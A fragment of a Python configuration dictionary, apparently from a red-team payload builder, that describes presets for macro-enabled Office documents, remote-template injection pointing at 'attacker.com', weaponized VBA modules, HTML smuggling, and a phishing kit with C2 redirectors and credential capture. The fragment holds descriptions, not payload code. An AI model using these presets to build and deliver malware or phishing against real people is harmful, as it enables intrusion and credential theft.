        "Same 'Create New' / no-upload caveats as the maldoc preset."
    ),
    "maldoc_doc": (
        "Legacy Word 'doc' format (macro-incompatible on modern Word; useful "
        "for downgrade-attack delivery). Same 'Create New' caveats apply."
    ),
    "maldoc_pptm": (
        "'pptm' PowerPoint format. Same 'Create New' / no-upload caveats as "
        "the maldoc preset."
    ),
    "maldoc_ppam": (
        "'ppam' PowerPoint add-in format. Same 'Create New' / no-upload "
        "caveats as the maldoc preset."
    ),
    "maldoc_remote_template": (
        "docx referencing a remote DOTM template: '0.9q DOTM Remote URL' "
        "ships the builder placeholder "
        "'https://attacker.com/template.dotm' - host the weaponized "
        "template yourself and override the URL per formats entry."
    ),
    "vba_module": (
        "'VBA Module Only' emits a weaponized .bas text module (no host "
        "document). Paste it into any macro-enabled Office file yourself; "
        "'0.9a MalDoc Type' and friends do not apply."
    ),
    "maldoc_matrix": (
        "'Build Matrix' compiles every '0.9r' loader x '0.9s' trigger x "
        "'0.9t' format variant (builder defaults) into one zip "
        "('0.9u Matrix Zip Output'). Expensive build - use it as a format "
        "validation pass, not for day-to-day runs."
    ),
    "html_smuggling": (
        "Back-compat alias for the 'html' preset: base64 HTML smuggling "
        "(document.html)."
    ),
    "full_matrix": (
        "'0.0g Build All Configurations' compiles every trigger x container "
        "variant into one master erebus_all_configs.zip; normal trigger / "
        "container selections are ignored, so the chain sets no '0.9 Trigger "
        "Type'. Expensive build (every variant is compiled + linked); use it "
        "as a delivery-mechanism validation pass, not for day-to-day runs. "
        "Set a large TIMEOUT (the phishing_kit-style workflows use 1800s)."
    ),
    "phishing_kit": (
        "One build yields the HTML-smuggling IA artifact plus the C2 "
        "redirector configs, a decoy document, and the phishing page kit "
        "('7.0'/'8.0'/'9.0' generators). The 7.x/8.x/9.x params sit at their "
        "builder defaults, several of which are placeholders that MUST be "
        "overridden per engagement: '7.1 Redirector Team Server URL' "
        "(https://10.0.0.5:8443), '7.2 Redirector Public Domain' "
        "(cdn.example.com), '8.2 Decoy Company Name' / '9.2 Phishing Org "
        "Name' (Acme Corporation), '9.3 Phishing Domain' (acme.com), "
        "'9.4 Phishing Redirect URL' (https://www.office.com). '9.5 GoPhish "
        "Webhook' defaults to empty (no webhook); set it to also POST "
        "captured credentials to GoPhish."
    ),
    "_uploads_excluded": (
        "Params requiring operator file uploads are intentionally absent "
        "from every preset and container overlay: '0.0b Custom Shellcode "
        "File', '0.0d Donut Input File', '0.1c Provided Loader File' "
        "(set automatically by daedalus_ia_pipeline), '0.2b XLL Ingest "
        "File', '0.9b Excel Source File', '0.13 Decoy File', '1.0 DLL "
        "Hijacking', '3.E6a Electron Custom Icon', '3.E6b Electron Payload "
        "Zip', '4.2 ISO Backdoor File', '5.4 MSI Backdoor File', "
        "'6.5 Codesign Cert', '0.9y VSCode Custom Icon'. Supply them via a "
        "formats-entry override when needed."
    ),
}